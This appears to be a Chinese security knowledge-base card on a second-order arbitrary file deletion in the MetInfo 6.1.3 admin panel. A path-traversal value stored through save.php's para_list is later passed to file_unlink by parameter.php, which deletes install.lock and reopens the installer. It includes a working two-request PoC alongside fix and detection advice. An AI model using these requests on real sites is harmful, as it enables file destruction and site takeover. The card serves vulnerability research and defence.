---
id: web-generic-file-inclusion-metinfo-parameter-plist-unlink-second-order-file-delete
title: MetInfo 6.1.3 后台二次任意文件删除：save.php 的 para_list 数组与变量变量 para<id> 未过滤写入 met_plist.info，parameter.php?action=del&type=5 取出后 file_unlink("../../".info) 路径穿越删 install.lock
type: scenario
domain: web
path: web/generic/file-inclusion
technique: metinfo-parameter-plist-unlink-second-order-file-delete
tags:
- php
- cms
- metinfo
- arbitrary-file-delete
- path-traversal
- unlink
- second-order
- admin
- code-audit
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1354
  verified_at: '2026-12-17T09:18:16+08:00'
  notes: 已对照原文全文与 7 张图片核对：parameter.php action=del 且 type==5 时 select met_plist 后 file_unlink("../../".$list[info]) 再 delete；save.php foreach para_list 取 $$para 与 $paraname 后 INSERT INTO met_plist；payload para_list[][type]=7&para_list[][id]=444&para444=../config/install.lock 入库（mysql 第 94 行）、parameter.php?action=del&type=5&id=444 触发删除；config 下 install.lock 消失、出现全新安装页，均与原文/图片一致。affected_versions 已清除：原文标题只称最新版，6.1.3 仅见于复现环境截图（目录名与安装页），属测试环境版本，非原文明确写的受影响版本；标题保留 6.1.3 为复现环境事实。dedup 复核：likely_duplicate 候选为 MetInfo 数据库备份恢复 dodelete_zip 反斜杠穿越删除（入口/函数/sink/平台均不同），非同一条链，dedup_review 理由成立。path 首段与 domain 一致；无 sources/source_url；无 CVE。
url: /docs/web/generic/file-inclusion/web-generic-file-inclusion-metinfo-parameter-plist-unlink-second-order-file-delete/
draft: false
kb_aliases:
- MetInfo 任意文件删除
- met_plist file_unlink
- parameter.php action=del type=5 删除文件
- save.php para_list 注入
- 二次任意文件删除
- install.lock 被删除重装
- MetInfo 6.1.3 后台删文件
---

## 一句话结论

MetInfo 6.1.3 后台一条二次（存储型）任意文件删除链：`admin/content/product/save.php?action=add` 对 URL 传入的 `para_list[][id]` / `para_list[][type]` 及对应请求变量 `para<id>`（变量变量）不做任何过滤就 `INSERT INTO met_plist`（paraid、info 可控）；随后 `admin/column/parameter/parameter.php?action=del&type=5&id=<paraid>` 查出该行并执行 `file_unlink("../../".$list[info])`，把 info 填 `../config/install.lock` 即可穿越到站点根删除 config/install.lock（删除后 /install/ 重新出现全新安装向导）。

## 原理

- **删除 sink**（parameter.php 52-69 行）：`elseif($action=="del")` → 若 `$type==5`：`$query="select * from $met_plist where paraid='$id' "`，对每行 `while($list = $db->fetch_array($result)) { file_unlink("../../".$list[info]); }`，随后 `delete from $met_plist where paraid='$id'`。拼在 info 前面的固定前缀只有 `../../`，info 来自数据库，不在删除时校验。
- **为什么能穿越**：`../../` 把 `admin/column/parameter/` 退到站点根，若 info 为 `../config/install.lock`，`../../` + `../config/install.lock` = `../../../config/install.lock` 即根目录 config/install.lock；info 可含任意 `../` 层数与文件名。
- **写入点**（admin/content/product/save.php 159-186 行）：遍历 `$para_list as $key=>$val`：`$val[type]!=4` 时 `$para="para".$val[id]`（拼出变量名），配合对应请求变量 `para<id>`（如 `para444`）取得值作为 info；`$val[type]==5` 时另有 `$paraname="para".$val[id]."name"`。最后 `INSERT INTO $met_plist SET listid='$id', paraid='$val[id]', info='$para', imgname='$paraname', module='$module', lang='$lang'`。`$para_list` 从 URL 传入，数组元素与 `para444` 变量都没有过滤。
- **为什么成立**：是二次（存储型）利用——危险值先由 save.php 的合法参数写入 met_plist，再由 parameter.php 的删除功能按 id 取出消费，消费点信任数据库内容，未做 `..`、绝对路径或目录前缀校验；同时 save.php 把 URL 数组键/变量变量直接拼进 INSERT，本身也未做字段白名单。
- **危害**：删除 install.lock 后 MetInfo 6.1.3 安装向导重新可用（全文安装页出现），可借重装接管站点；也能删除 Web 进程有权限的其它文件（配置、模板、缓存等），为后续攻击铺路。

## 触发条件

- 攻击者已登录 MetInfo 后台（管理员权限）。
- 可访问 `admin/content/product/save.php?action=add&id=<商品 id>`，PHP 正常解析 `para_list[][...]` 数组参数。
- 目标文件对 Web 进程可写/可删（如 config/install.lock）。
- 触发删除用 `admin/column/parameter/parameter.php?action=del&type=5&id=<paraid>`，id 与插入行的 paraid 一致。

## 利用步骤

1. 登录后台，发写入请求：`admin/content/product/save.php?action=add&id=46&para_list[][type]=7&para_list[][id]=444&para444=../config/install.lock`。
   - `para_list[][type]=7`（非 4，进入变量名分支）、`para_list[][id]=444` 使 `paraid=444`；`para444` 的值成为 info。
2. 确认入库：查询 met_plist 可见 `paraid=444, info=../config/install.lock` 的行（截图里 mysql 结果第 94 行）。
3. 触发删除：访问 `admin/column/parameter/parameter.php?action=del&type=5&id=444`，`$type==5` 分支 `select * from met_plist where paraid='444'` → `file_unlink("../../" . "../config/install.lock")`，删除站点根 config/install.lock。
4. 验证：`ls config/` 删除前有 install.lock（config_safe.php、install.lock、tablepre.php、database.inc.php、metinfo.inc.php），删除后 install.lock 消失（余 4 个文件）；访问站点安装入口出现 MetInfo 6.1.3 全新安装页（最终用户授权许可协议/系统环境检测/数据库设置…）。

## PoC

```text
# 步骤 1：利用 save.php 的 para_list 把恶意 info 写入 met_plist（paraid=444）
http://www.example.com/admin/content/product/save.php?action=add&id=46&para_list[][type]=7&para_list[][id]=444&para444=../config/install.lock

# 步骤 2：触发 parameter.php 删除分支的 file_unlink("../../".info)
http://www.example.com/admin/column/parameter/parameter.php?action=del&type=5&id=444

# 效果：删除相对 admin/column/parameter/ 的 ../../../config/install.lock（站点根 config/install.lock）
```

注：`id=46` 为 save.php 要求的已有商品/内容 id（视目标数据调整）；`id=444` 是新建的 paraid，非必须为 444，只要两步一致即可。

## 变体与关联

- 同类“先入库后 unlink”的二次任意文件删除见 [[web-generic-file-inclusion-cms-image-url-second-order-unlink-delete]]；同路径下更一般的 unlink 穿越删除卡：[[web-generic-file-inclusion-baijiacms-file-delete-path-traversal-unlink]]、[[web-generic-file-inclusion-bosscms-backup-delete-id-traversal-unlink]]、[[web-generic-file-inclusion-bosscms-ueditor-delete-path-traversal-unlink]]、[[web-generic-file-inclusion-discuz-admin-replybgnew-unlink-delete]]。
- 删除 install.lock 后的 CMS 重装利用模式见 [[web-generic-auth-cms-reinstall-install-lock-check-patterns]]。
- 同版本 MetInfo 6.1.3 的其它后台链：备份恢复 getshell [[web-generic-file-upload-metinfo-databack-zip-validation-dounzip-traversal]]、变量覆盖存储型 XSS [[web-generic-xss-metinfo-var-overwrite-url-array-met-adminfile-stored-xss]]。
- 变体：save.php 也可用 `para_list[][type]=5` 走 $paraname 分支；info 可填任意 `../` 层数删其他 Web 可写文件。

## 检测与防御

- 修复：`file_unlink` 前用 realpath 归一化并校验目标在允许基目录（上传/图片目录）内，拒绝 info 含 `..` 或绝对路径；对 `para_list` 的 id/type 做白名单校验（仅允许已存在参数 id 与枚举值）；不要把 URL 参数经变量变量拼进 SQL（同时消除注入）。
- 检测：审计 met_plist 中 info 含 `..`/`/` 起始的异常行；监控对 config/install.lock 与 config 目录的 unlink/删除行为；后台参数删除接口异常 id 访问告警。
- 缓解：Web 进程对 config 等目录只读；备份 install.lock 并限制 /install/ 访问；及时升级 MetInfo 版本。
